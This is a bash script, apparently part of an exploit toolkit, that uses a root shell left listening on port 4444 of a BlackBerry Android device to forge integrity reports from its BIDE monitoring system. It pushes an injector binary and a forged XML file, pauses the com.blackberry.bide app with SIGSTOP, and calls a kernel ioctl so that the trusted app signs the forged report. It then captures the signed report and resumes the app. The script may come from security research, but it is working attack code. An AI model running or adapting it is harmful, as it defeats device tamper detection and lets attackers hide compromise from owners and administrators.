#!/usr/bin/env bash
# Demonstrate BIDE_IOCTL_INJECT_REPORT (128): the kernel hashes a caller-
# supplied kbide XML, has the blackber TA sign it, and queues the bundle.
# The gate is bide_ctl's nonce, read from the exploit's [B] dump.
#
# Requirements: parked root shell 127.0.0.1:4444 on a FRESH boot where the
# kernel's BIDE tz counter still matches the TA's (do not run direct 2002
# probes on the same boot), /data/local/tmp/bide_ctx.bin, and /tmp/bide_inject
# built from tools/bide_inject.c.
#
# The JBIDE consumer (persistent com.blackberry.bide) is SIGSTOPped so our
# root read() wins the report, then SIGCONTed.  A successful inject advances
# the ctl counter behind the app's back; expect BIDE hiccups until reboot.
#
# Usage: bash tools/run_bide_inject.sh [/tmp/forged.xml]
set -u
cd "$(dirname "$0")/.." || exit 1
XML=${1:-/tmp/forged.xml}
OUT=/tmp/forged_report.bin

adb pull /data/local/tmp/bide_ctx.bin /tmp/bide_ctx.bin >/dev/null || {
    echo "no bide_ctx.bin"; exit 1; }
python3 -I tools/ctl_nonce.py /tmp/bide_ctx.bin /tmp/ctl_hashes.bin 256 || exit 1
adb push /tmp/bide_inject /data/local/tmp/bide_inject >/dev/null || exit 1
adb push /tmp/ctl_hashes.bin /data/local/tmp/ctl_hashes.bin >/dev/null || exit 1
adb push "$XML" /data/local/tmp/forged.xml >/dev/null || exit 1

{
    echo 'chmod 755 /data/local/tmp/bide_inject; chmod 600 /data/local/tmp/ctl_hashes.bin'
    echo 'P=$(pidof com.blackberry.bide); echo "bide pid=$P"'
    echo 'kill -STOP "$P" 2>/dev/null; sleep 1'
    echo 'ps -o PID,STAT,NAME -p "$P" 2>/dev/null'
    echo 'rm -f /data/local/tmp/forged_report.bin'
    echo '( timeout 10 cat /dev/bide > /data/local/tmp/forged_report.bin ) & RP=$!'
    echo 'sleep 1'
    echo 'env LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 /data/local/tmp/bide_inject /data/local/tmp/ctl_hashes.bin /data/local/tmp/forged.xml; echo "INJ_RC=$?"'
    echo 'sleep 2; kill $RP 2>/dev/null'
    echo 'kill -CONT "$P" 2>/dev/null; echo "app resumed"'
    echo 'ls -l /data/local/tmp/forged_report.bin'
    echo exit
} | timeout 60 adb shell 'toybox nc 127.0.0.1 4444' > /tmp/bide_inject.out 2>&1

cat /tmp/bide_inject.out
adb pull /data/local/tmp/forged_report.bin "$OUT" >/dev/null 2>&1 || true
[ -s "$OUT" ] && python3 -I tools/parse_bide_report.py "$OUT"
